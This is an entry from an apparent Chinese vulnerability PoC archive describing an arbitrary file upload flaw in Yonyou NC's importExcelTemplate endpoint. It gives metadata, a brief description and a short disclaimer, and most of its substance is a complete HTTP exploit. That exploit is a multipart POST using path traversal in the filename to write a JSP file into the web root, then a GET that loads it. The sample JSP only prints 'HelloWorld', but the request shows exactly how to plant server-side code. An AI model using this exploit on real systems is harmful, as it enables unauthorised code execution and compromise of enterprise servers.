---
title: 用友NC importExcelTemplate 任意文件上传
cve: ''
severity: 高危
type: 任意文件上传
vendor: 用友
product: 用友NC
published: '2025-08-15'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9914.html
biupoc_url: https://poc.biu.life/ti/HlGrWeDfdV8lj85POoNWYcdfDAK58wPruvajb9VKJ39bmgbaHBMNuh-56BRSalPezo2haYlwKO5I35gODoEUIEgcVGYeVPfpm24
references:
- https://mrxn.net/jswz/yonyou-importExcelTemplate-upload-rce.html
- https://mrxn.net/jswz/yonyou-nc-importExcelTemplate-upload-rce.html
- https://cn-sec.com/archives/5041754.html
- https://blog.csdn.net/m0_62828084/article/details/145720536
- https://www.cnblogs.com/pursue-security/p/17775858.html
- https://cn-sec.com/archives/2696876.html
- https://www.cnblogs.com/cn-gov/p/14134013.html
- https://mrxn.net/jswz/yonyou-ncc-LfwFileUploadServlet-rce.html
---

# 用友NC importExcelTemplate 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HlGrWeDfdV8lj85POoNWYcdfDAK58wPruvajb9VKJ39bmgbaHBMNuh-56BRSalPezo2haYlwKO5I35gODoEUIEgcVGYeVPfpm24) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件上传
- **影响产品**：用友NC
- **收录日期**：2025-08-15
- **PoC 状态**：Public

## 描述

用友NC的importExcelTemplate模块存在任意文件上传漏洞。攻击者可通过构造恶意上传请求，绕过文件类型限制，将任意文件上传至服务器。

## PoC

```http
POST /portal/pt/infopathimport/importExcelTemplate?pageId=login HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryNAL3EsrdN90G1hgq

------WebKitFormBoundaryNAL3EsrdN90G1hgq
Content-Disposition: form-data; name="Filedata"; filename="./.\webapps\nc_web\2.jsp"
application/octet-stream

<% out.println("HelloWorld");%>
------WebKitFormBoundaryNAL3EsrdN90G1hgq--


GET /2.jsp HTTP/1.1
```

独立文件：[`pocs/2025/2025_用友nc-importexceltemplate-任意文件上传.http`](../../pocs/2025/2025_用友nc-importexceltemplate-任意文件上传.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9914.html
- https://mrxn.net/jswz/yonyou-importExcelTemplate-upload-rce.html
- https://mrxn.net/jswz/yonyou-nc-importExcelTemplate-upload-rce.html
- https://cn-sec.com/archives/5041754.html
- https://blog.csdn.net/m0_62828084/article/details/145720536
- https://www.cnblogs.com/pursue-security/p/17775858.html
- https://cn-sec.com/archives/2696876.html
- https://www.cnblogs.com/cn-gov/p/14134013.html
- https://mrxn.net/jswz/yonyou-ncc-LfwFileUploadServlet-rce.html
